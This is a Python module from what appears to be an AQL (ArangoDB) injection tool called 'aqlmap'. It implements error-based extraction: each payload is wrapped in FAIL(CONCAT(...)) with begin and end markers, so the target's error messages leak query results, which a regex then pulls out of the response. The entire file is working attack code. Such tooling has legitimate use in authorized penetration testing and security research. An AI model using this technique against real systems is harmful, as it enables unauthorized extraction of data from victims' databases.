"""Error-based extraction using FAIL() function with markers."""

import re
from typing import Optional

from .base import ExtractionMethod


class ErrorBasedExtraction(ExtractionMethod):
    """Error-based extraction using FAIL() function with markers."""
    
    BEGIN_MARKER = "aqlmap-begin"
    END_MARKER = "aqlmap-end"
    
    def wrap_payload(self, payload: str) -> str:
        """Wrap payload with FAIL and CONCAT markers.
        
        Args:
            payload: Raw AQL payload (e.g., CURRENT_DATABASE())
            
        Returns:
            str: Wrapped as FAIL(CONCAT("aqlmap-begin", <payload>, "aqlmap-end"))
        """
        return f'FAIL(CONCAT("{self.BEGIN_MARKER}",{payload},"{self.END_MARKER}"))'
    
    def extract_result(self, response: str) -> Optional[str]:
        """Extract data between markers from error message.
        
        Args:
            response: Error response from target
            
        Returns:
            Optional[str]: Extracted value or None
        """
        # Look for the markers in the response
        pattern = rf"{re.escape(self.BEGIN_MARKER)}(.*?){re.escape(self.END_MARKER)}"
        match = re.search(pattern, response, re.DOTALL)
        
        if match:
            return match.group(1)
        
        return None
